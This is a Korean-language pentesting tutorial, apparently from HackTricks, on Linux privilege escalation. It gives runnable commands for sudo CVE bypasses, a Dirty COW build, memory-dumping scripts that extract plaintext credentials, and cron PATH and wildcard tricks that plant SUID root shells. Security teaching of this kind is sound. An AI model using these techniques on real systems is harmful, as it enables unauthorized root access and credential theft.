# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux 권한 상승

{{#include ../../../banners/hacktricks-training.md}}

더 폭넓은 배경 정보와 과거의 열거 워크플로를 알아보려면 참고 자료에 나열된 g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation, linux-private-i를 비교해 보세요.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>시스템 정보

### <span class="translation-source-anchor" id="os-info"></span>OS 정보

먼저 실행 중인 OS에 대해 알아보겠습니다

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### 경로

**`PATH` 변수에 포함된 폴더 중 쓰기 권한이 있는 폴더가 있다면** 일부 라이브러리나 바이너리를 가로챌 수 있습니다:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>환경 정보

환경 변수에 흥미로운 정보, 비밀번호 또는 API 키가 있나요?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>커널 익스플로잇

커널 버전을 확인하고 권한 상승에 사용할 수 있는 익스플로잇이 있는지 살펴보세요

[커널/LPE/CVE 섹션](../../main-system-information/kernel-lpe-cves/README.md)에는 로컬 권한 상승 사례와 Binary Exploitation의 심층적인 Linux 커널 분석 글 링크가 모여 있습니다. 사례를 테스트하기 전에 영향을 받는 빌드와 구성을 확인하세요.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

취약한 커널 목록과 이미 **컴파일된 익스플로잇**을 여기서 찾을 수 있습니다: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) 및 [exploitdb 익스플로잇](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
**컴파일된 익스플로잇**을 찾을 수 있는 다른 사이트: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

해당 웹사이트에서 취약한 커널 버전을 모두 추출하려면 다음을 실행하세요:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

커널 익스플로잇을 찾는 데 도움이 되는 도구:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (피해 시스템에서 실행하며, 커널 2.x용 익스플로잇만 확인)

항상 **Google에서 커널 버전을 검색하세요**. 사용 중인 커널 버전이 커널 익스플로잇에 명시되어 있을 수도 있으므로, 해당 익스플로잇이 유효한지 확실히 알 수 있습니다.

추가 커널 익스플로잇 기법:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2016-5195-dirtycow"></span>CVE-2016-5195(더티 카우)

Linux 권한 상승 - Linux 커널 <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo 버전

다음에 나오는 취약한 sudo 버전을 기준으로:

```bash
searchsploit sudo
```

이 grep을 사용해 sudo 버전이 취약한지 확인할 수 있습니다.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

업스트림 sudo **1.9.14~1.9.17**에서는 sudo가 사용자가 제어하는 디렉터리에서 `/etc/nsswitch.conf`를 불러올 때, 권한이 없는 로컬 사용자가 `--chroot` 옵션을 통해 root 권한으로 상승할 수 있습니다. 업스트림에서는 **1.9.17p1**에서 이 문제를 수정했습니다. `sudo -V`는 `PATH`에서 선택된 바이너리만 표시하므로, 관련 경로에 있는 root-setuid가 설정된 실행 가능한 sudo 바이너리를 모두 확인하세요. 배포판 패키지에는 업스트림 버전 문자열을 변경하지 않고 수정 사항이 백포트될 수 있으므로, 공급업체 패키지의 상태도 확인하세요. [sudo 유지 관리자 권고문](https://www.openwall.com/lists/oss-security/2025/06/30/3)을 참조하세요.<sup>[[28]](#references)[[29]](#references)</sup>

이 [취약점](https://nvd.nist.gov/vuln/detail/CVE-2025-32463)을 악용하는 [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot)가 있습니다. 익스플로잇을 실행하기 전에 `sudo` 버전이 취약하며 `chroot` 기능을 지원하는지 확인하세요.  

자세한 내용은 원본 [취약점 권고문](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)을 참조하세요.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Sudo 호스트 기반 규칙 우회(CVE-2025-32462)

업스트림 sudo **1.8.8~1.9.17**에서는 호스트 기반 sudoers 규칙을 평가할 때 `sudo -h <host>`의 **사용자 제공 호스트 이름**을 **실제 호스트 이름** 대신 사용할 수 있습니다. 업스트림에서는 **1.9.17p1**에서 이 문제를 수정했습니다. 다만 사용자는 선택한 호스트에 일치하는 sudoers 항목이 있어야 합니다. 공급업체의 백포트와 대체 sudo 바이너리, 로컬 정책도 확인하세요. [sudo 유지 관리자 권고문](https://www.openwall.com/lists/oss-security/2025/06/30/2)을 참조하세요.<sup>[[29]](#references)</sup>

Requirements:
- 취약한 sudo 버전
- 호스트별 sudoers 규칙(호스트가 현재 호스트 이름도 `ALL`도 아님)

sudoers 패턴 예:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

허용된 호스트를 스푸핑하여 악용:

```bash
sudo -h devbox id
sudo -h devbox -i
```

선택한 이름을 확인하는 과정에서 처리가 멈춘다면, 호스트에서 해당 이름이 어떻게 확인되는지 검증하세요. 로그나 구성 파일에 이름이 표시된다는 사실만으로 그 이름을 확인할 수 있는 것은 아니며, `/etc/hosts`를 변경하려면 일반적으로 권한 있는 쓰기 권한이 필요합니다.

#### sudo < v1.8.28

이 [업스트림 Runas UID 우회](https://ubuntu.com/security/CVE-2019-14287)가 성립하려면 root를 제외하면서 `ALL` 사용자로 명령을 실행할 수 있도록 허용하는 유효한 sudo 규칙이 필요합니다. 예: `(ALL, !root) /bin/bash`. 호출자는 인증 요건을 포함해 해당 규칙을 사용할 권한도 있어야 합니다. 설치된 패키지의 권고문을 확인하세요. 공급업체는 표시된 업스트림 버전이 여전히 1.8.28 미만인 릴리스에도 수정 사항을 백포트했습니다. `!root` 규칙이나 오래된 버전만으로는 취약하다고 단정할 수 없습니다. 수동으로 열거하는 동안 권한이 필요한 명령을 테스트하지 마세요.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesg 서명 확인 실패

HTB의 **smasher2 박스**에서 이 취약점을 악용하는 방법의 **예시**를 확인하세요

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>추가 시스템 열거

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>가능한 방어 기법 열거

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SElinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>컨테이너 탈출

컨테이너 내부에 있다면 먼저 다음 컨테이너 보안 섹션을 살펴본 다음, 런타임별 악용 페이지로 이동하세요:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>드라이브

**무엇이 어디에, 어떤 이유로 마운트되거나 마운트 해제되어 있는지** 확인하세요. 마운트 해제된 항목이 있다면 마운트한 뒤 비공개 정보를 확인해 볼 수 있습니다.

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>유용한 소프트웨어

유용한 바이너리 열거

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

또한 **컴파일러가 설치되어 있는지** 확인하세요. 커널 익스플로잇을 사용해야 할 때 유용합니다. 익스플로잇은 사용할 머신이나 유사한 환경에서 컴파일하는 것이 좋습니다.

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>취약한 소프트웨어가 설치되어 있는지 확인

**설치된 패키지와 서비스의 버전**을 확인하세요. 예를 들어, 권한 상승에 악용할 수 있는 오래된 Nagios 버전이 있을 수 있습니다…\
의심스러운 설치 소프트웨어는 버전을 수동으로 확인하는 것이 좋습니다.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

머신에 SSH로 접속할 수 있다면 **openVAS**를 사용해 머신에 설치된 소프트웨어 중 오래되었거나 취약한 것이 있는지 확인할 수도 있습니다.

> [!NOTE] > _이 명령어는 대부분 쓸모없는 정보를 대량으로 표시하므로, 설치된 소프트웨어 버전 중 알려진 익스플로잇에 취약한 것이 있는지 확인해 주는 OpenVAS 등의 애플리케이션을 사용하는 것이 좋습니다._

## <span class="translation-source-anchor" id="processes"></span>프로세스

**실행 중인 프로세스**를 살펴보고, **필요 이상의 권한을 가진 프로세스**가 있는지 확인하세요(예를 들어 tomcat이 root 권한으로 실행되는 경우).

```bash
ps aux
ps -ef
top -n 1
```

권한 상승에 악용할 수 있으므로 실행 중인 [**electron/cef/chromium 디버거**가 있는지 반드시 확인하세요](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas**는 프로세스의 명령줄에서 `--inspect` 매개변수를 확인해 해당 디버거를 찾아냅니다.\
또한 **프로세스 바이너리에 대한 권한**도 확인하세요. 누군가의 파일을 덮어쓸 수 있을지도 모릅니다.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>사용자가 다른 부모-자식 프로세스 체인

부모와 **다른 사용자**로 실행되는 자식 프로세스가 반드시 악성인 것은 아니지만, 유용한 **분석 신호**입니다. 일부 전환은 예상 가능한 동작입니다(`root`가 서비스 사용자를 생성하거나, 로그인 관리자가 세션 프로세스를 생성하는 경우). 하지만 특이한 체인은 래퍼, 디버그 도우미, 지속성 메커니즘 또는 취약한 런타임 신뢰 경계를 드러낼 수 있습니다.

빠른 검토:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

예상 밖의 체인을 발견하면 부모 프로세스의 명령줄과 동작에 영향을 주는 모든 파일(`config`, `EnvironmentFile`, 도우미 스크립트, 작업 디렉터리, 쓰기 가능한 인수)을 살펴보세요. 실제 권한 상승 경로 중에는 자식 프로세스 자체는 쓰기 가능하지 않았지만, **부모가 제어하는 구성**이나 도우미 체인이 취약점이었던 경우가 여러 번 있었습니다.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>삭제된 실행 파일 및 삭제 후에도 열린 파일

런타임 아티팩트는 **삭제된 후에도** 계속 접근할 수 있는 경우가 많습니다. 이는 권한 상승에 유용할 뿐 아니라, 민감한 파일을 이미 열어 둔 프로세스에서 증거를 복구할 때도 도움이 됩니다.

삭제된 실행 파일 확인:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

`/proc/<PID>/exe`가 `(deleted)`를 가리킨다면, 해당 프로세스는 메모리에 남아 있는 이전 바이너리 이미지를 계속 실행 중입니다. 다음과 같은 이유로 조사할 필요가 있음을 보여 주는 강력한 신호입니다.

- 삭제된 실행 파일에 유용한 문자열이나 자격 증명이 들어 있을 수 있습니다.
- 실행 중인 프로세스에서 여전히 유용한 파일 디스크립터를 확인할 수 있습니다.
- 삭제된 권한 상승용 바이너리는 최근 변조나 정리 시도를 나타낼 수 있습니다.

시스템 전체에서 삭제 후에도 열린 파일 수집:

```bash
lsof +L1
```

흥미로운 디스크립터를 발견하면 직접 복구하세요.

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

프로세스가 삭제된 비밀 정보, 스크립트, 데이터베이스 내보내기 파일 또는 플래그 파일을 여전히 열어 둔 경우 특히 유용합니다.

### <span class="translation-source-anchor" id="process-monitoring"></span>프로세스 모니터링

[**pspy**](https://github.com/DominicBreuker/pspy) 같은 도구로 프로세스를 모니터링할 수 있습니다. 자주 실행되는 취약한 프로세스나 특정 요구 사항이 충족될 때 실행되는 프로세스를 식별하는 데 매우 유용합니다.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>sudo를 이용한 Linux ProcMon

[Linux용 ProcMon](https://github.com/microsoft/ProcMon-for-Linux)은 선택한 프로세스와 시스템 호출을 추적하고 SQLite 추적 파일로 저장할 수 있습니다. `sudo -l`에서 제한 없이 루트 권한으로 실행 가능한 `procmon` 명령이 허용된다면, 다른 사용자의 프로세스 입력이나 출력을 관찰할 수 있는지 고려하세요. 이 권한은 검토를 시작할 단서일 뿐입니다. 추적기 지원 여부, 실제 적용 정책, 적합한 프로세스의 활동이 모두 중요합니다. 추적 파일에는 비밀 정보가 포함될 수 있으므로, 승인된 내보내기 파일을 신중히 살펴보고 관련 없는 프로세스는 수집하지 마세요.

### <span class="translation-source-anchor" id="process-memory"></span>프로세스 메모리

일부 서버 서비스는 **메모리 내부에 자격 증명을 평문으로 저장합니다**.\
일반적으로 다른 사용자의 프로세스 메모리를 읽으려면 **루트 권한**이 필요합니다. 따라서 이미 루트 권한을 보유한 상태에서 추가 자격 증명을 찾으려는 경우에 더 유용합니다.\
하지만 **일반 사용자도 자신이 소유한 프로세스의 메모리를 읽을 수 있다**는 점에 유의하세요.

> [!WARNING]
> 요즘 대부분의 시스템은 기본적으로 **ptrace를 허용하지 않는다**는 점에 유의하세요. 따라서 권한이 제한된 사용자 계정으로는 해당 계정에 속한 다른 프로세스를 덤프할 수 없습니다.
>
> _**/proc/sys/kernel/yama/ptrace_scope**_ 파일은 ptrace 접근성을 제어합니다:
>
> - **kernel.yama.ptrace_scope = 0**: UID가 같으면 모든 프로세스를 디버깅할 수 있습니다. 이는 ptrace가 작동하던 고전적인 방식입니다.
> - **kernel.yama.ptrace_scope = 1**: 부모 프로세스만 디버깅할 수 있습니다.
> - **kernel.yama.ptrace_scope = 2**: CAP_SYS_PTRACE 기능이 필요하므로 관리자만 ptrace를 사용할 수 있습니다.
> - **kernel.yama.ptrace_scope = 3**: ptrace로 추적할 수 있는 프로세스가 없습니다. 이 설정을 적용하면 재부팅해야 ptrace를 다시 사용할 수 있습니다.

비밀번호 보관소를 잠시 잠금 해제하는 동일한 UID의 프로세스는 별도의 자격 증명 경계가 될 수 있습니다. 추적이 허용되면 활성 상태이며 덤프 가능한 프로세스가 입력 시스템 호출이나 메모리를 통해 보관소 비밀번호를 노출할 수 있습니다. 암호화된 보관소 파일 자체는 여전히 보호되더라도 그렇습니다. `ptrace_scope=0`은 여러 전제 조건 중 하나일 뿐입니다: 자격 증명이 일치하는지, 대상 프로세스가 덤프 가능한지, 다른 Linux 보안 모듈이 적용되는지, 그리고 프로세스가 얼마나 오래 실행되는지도 중요합니다. 보관소 항목을 Unix 루트 로그인에 사용할 수 있는지는 별도의 자격 증명 재사용 검사를 통해 확인해야 합니다. 일상적인 열거에서는 입력 내용을 캡처하거나 비밀 정보를 출력하지 말고, 정책과 후보 프로세스 또는 보관소 경로를 보고해야 합니다. [커널의 Yama 문서](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html)와 [ptrace 접근 검사](https://man7.org/linux/man-pages/man2/ptrace.2.html)를 참조하세요.

#### GDB

예를 들어 FTP 서비스의 메모리에 접근할 수 있다면 힙을 가져와 그 안에서 자격 증명을 검색할 수 있습니다.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB 스크립트

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps 및 /proc/$pid/mem

주어진 프로세스 ID에 대해 **maps는 해당 프로세스의 가상 주소 공간에서 메모리가 어떻게 매핑되어 있는지** 보여 줍니다. 또한 **매핑된 각 영역의 권한**도 표시합니다. **mem** 의사 파일은 **프로세스의 메모리 자체를 노출합니다**. **maps** 파일에서 **읽을 수 있는 메모리 영역**과 해당 영역의 오프셋을 확인할 수 있습니다. 이 정보를 사용해 **mem 파일에서 해당 위치로 이동하고 읽을 수 있는 모든 영역을 덤프**하여 파일로 저장합니다.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem`은 가상 메모리가 아닌 시스템의 **물리** 메모리에 대한 접근을 제공합니다. 커널의 가상 주소 공간은 /dev/kmem을 사용해 액세스할 수 있습니다.\
일반적으로 `/dev/mem`은 **root** 사용자와 **kmem** 그룹만 읽을 수 있습니다.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>Linux용 ProcDump

ProcDump는 Windows용 Sysinternals 도구 모음에 포함된 클래식 ProcDump 도구를 Linux용으로 재구현한 것입니다. [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)에서 다운로드하세요.

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>도구

프로세스 메모리를 덤프하려면 다음 방법을 사용할 수 있습니다.

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_root 권한 요구 사항을 직접 제거하고 자신이 소유한 프로세스를 덤프할 수 있습니다.
- [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf)의 스크립트 A.5 (root 권한 필요)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>프로세스 메모리에서 자격 증명 찾기

#### <span class="translation-source-anchor" id="manual-example"></span>수동 예시

인증자 프로세스가 실행 중인 것을 확인했다면:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

프로세스를 덤프한 다음(프로세스 메모리를 덤프하는 다양한 방법은 앞 절을 참조) 메모리에서 자격 증명을 검색할 수 있습니다.

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### <span class="translation-source-anchor" id="mimipenguin"></span>미미펭귄

[**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) 도구는 메모리에서 **평문 자격 증명을 탈취하고** 몇 가지 **잘 알려진 파일**에서도 자격 증명을 가져옵니다. 제대로 작동하려면 root 권한이 필요합니다.

| 기능                                           | 프로세스 이름         |
| ------------------------------------------------- | -------------------- |
| GDM 비밀번호 (Kali 데스크톱, Debian 데스크톱)       | gdm-password         |
| Gnome 키링 (Ubuntu 데스크톱, ArchLinux 데스크톱) | gnome-keyring-daemon |
| LightDM (Ubuntu 데스크톱)                          | lightdm              |
| VSFTPd (활성 FTP 연결)                   | vsftpd               |
| Apache2 (활성 HTTP 기본 인증 세션)         | apache2              |
| OpenSSH (활성 SSH 세션 - sudo 사용)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>정규식 검색/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>예약 작업/크론 작업

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher)가 root로 실행됨 – 웹 기반 스케줄러 권한 상승

웹 “Crontab UI” 패널(alseambusher/crontab-ui)이 root로 실행되고 루프백에만 바인딩되어 있어도, SSH 로컬 포트 포워딩을 통해 접속한 다음 권한이 높은 작업을 만들어 권한을 상승시킬 수 있습니다.<sup>[[1]](#references)[[4]](#references)</sup>

일반적인 공격 흐름
- `ss -ntlp` / `curl -v localhost:8000`을 사용해 루프백 전용 포트(예: 127.0.0.1:8000)와 기본 인증 영역을 확인합니다.
- 운영 관련 아티팩트에서 자격 증명을 찾습니다:
  - `zip -P <password>`이 포함된 백업/스크립트
  - `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`를 노출하는 systemd 유닛
- 터널을 만들고 로그인합니다:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- 높은 권한의 작업을 만들고 즉시 실행합니다(SUID 셸 생성):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- 다음과 같이 사용합니다:
```bash
/tmp/rootshell -p   # root shell
```

보안 강화
- Crontab UI를 root로 실행하지 마세요. 전용 사용자와 최소 권한으로 제한하세요.
- localhost에 바인딩하고 방화벽/VPN으로 접근을 추가 제한하세요. 비밀번호를 재사용하지 마세요.
- 유닛 파일에 비밀 정보를 넣지 마세요. 비밀 정보 저장소나 root만 읽을 수 있는 EnvironmentFile을 사용하세요.
- 요청 시 실행되는 작업에 대한 감사/로깅을 활성화하세요.

예약 작업 중 취약한 것이 있는지 확인합니다. root가 실행하는 스크립트를 악용할 수 있을지도 모릅니다(와일드카드 취약점? root가 사용하는 파일을 수정할 수 있나요? 심볼릭 링크를 사용할 수 있나요? root가 사용하는 디렉터리에 특정 파일을 만들 수 있나요?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

`run-parts`를 사용하는 경우 실제로 실행되는 이름을 확인합니다:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

이렇게 하면 오탐을 방지할 수 있습니다. 쓰기 가능한 주기적 실행 디렉터리도 페이로드 파일 이름이 로컬 `run-parts` 규칙과 일치할 때만 유용합니다.

### <span class="translation-source-anchor" id="cron-path"></span>Cron 경로

예를 들어, _/etc/crontab_ 에서 다음 PATH를 확인할 수 있습니다: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_사용자 "user"에게 /home/user에 대한 쓰기 권한이 있다는 점에 유의하세요_)

이 crontab에서 root 사용자가 경로를 설정하지 않고 명령이나 스크립트를 실행하려는 경우를 생각해 보세요. 예를 들면 다음과 같습니다. _\* \* \* \* root overwrite.sh_\
그러면 다음 방법으로 root 셸을 얻을 수 있습니다.

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>와일드카드를 사용하는 스크립트를 통한 cron 악용(와일드카드 인젝션)

root가 실행하는 스크립트의 명령에 “**\***”가 포함되어 있으면, 이를 악용해 예상치 못한 동작(예: 권한 상승)을 일으킬 수 있습니다. 예:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**와일드카드 앞에 다음과 같이 경로가 붙어 있으면** _**/some/path/\***_ **, 취약하지 않습니다(** _**./\***_ **도 마찬가지입니다).**

와일드카드 악용 기법을 더 알아보려면 다음 페이지를 참고하세요.


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>cron 로그 파서의 Bash 산술 확장 인젝션

Bash 산술식은 신뢰할 수 없는 텍스트를 식으로 해석할 수 있습니다. 영향을 받는 Bash 실행 환경에서는 해당 식의 배열 첨자가 명령 치환을 평가할 수 있습니다. 권한이 있는 cron/파서가 공격자가 제어하는 로그 텍스트를 이러한 산술 비교식에 넣으면, 파서의 권한으로 치환 명령이 실행될 수 있습니다.<sup>[[22]](#references)</sup> 이는 정확한 Bash 식과 버전에 따라 달라집니다. 확장된 변수 안에 있는 `$(...)0` 문자열만으로는 재평가가 일어남을 확실히 입증할 수 없습니다.

입력값은 파일 메타데이터나 사용자 쓰기 가능 위치에서 읽은 다른 필드에서 올 수도 있습니다. 예를 들어, 이미지의 `Producer` 태그를 읽어 `[[ "$producer" -eq "expected" ]]`와 비교하는 권한이 있는 정리 스크립트는 변수를 따옴표로 감쌌더라도 산술 비교를 수행합니다. 실행 예약 시 적용되는 사용자 권한, 태그를 제공할 수 있는 파일, 비교 전에 수행되는 변환, 그리고 정확한 Bash 동작을 추적하세요. 텍스트 레이블에는 문자열 비교를 사용하고, 숫자에는 산술 연산 전에 입력값이 10진수 숫자로만 이루어졌는지 검증하세요. [Bash 산술 규칙](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html)을 참고하세요.

- 일반적인 취약 패턴:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- 배열 첨자 메커니즘을 안전하게 로컬에서 확인하는 방법(권한이 있는 프로세스나 파일 변경 없음):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

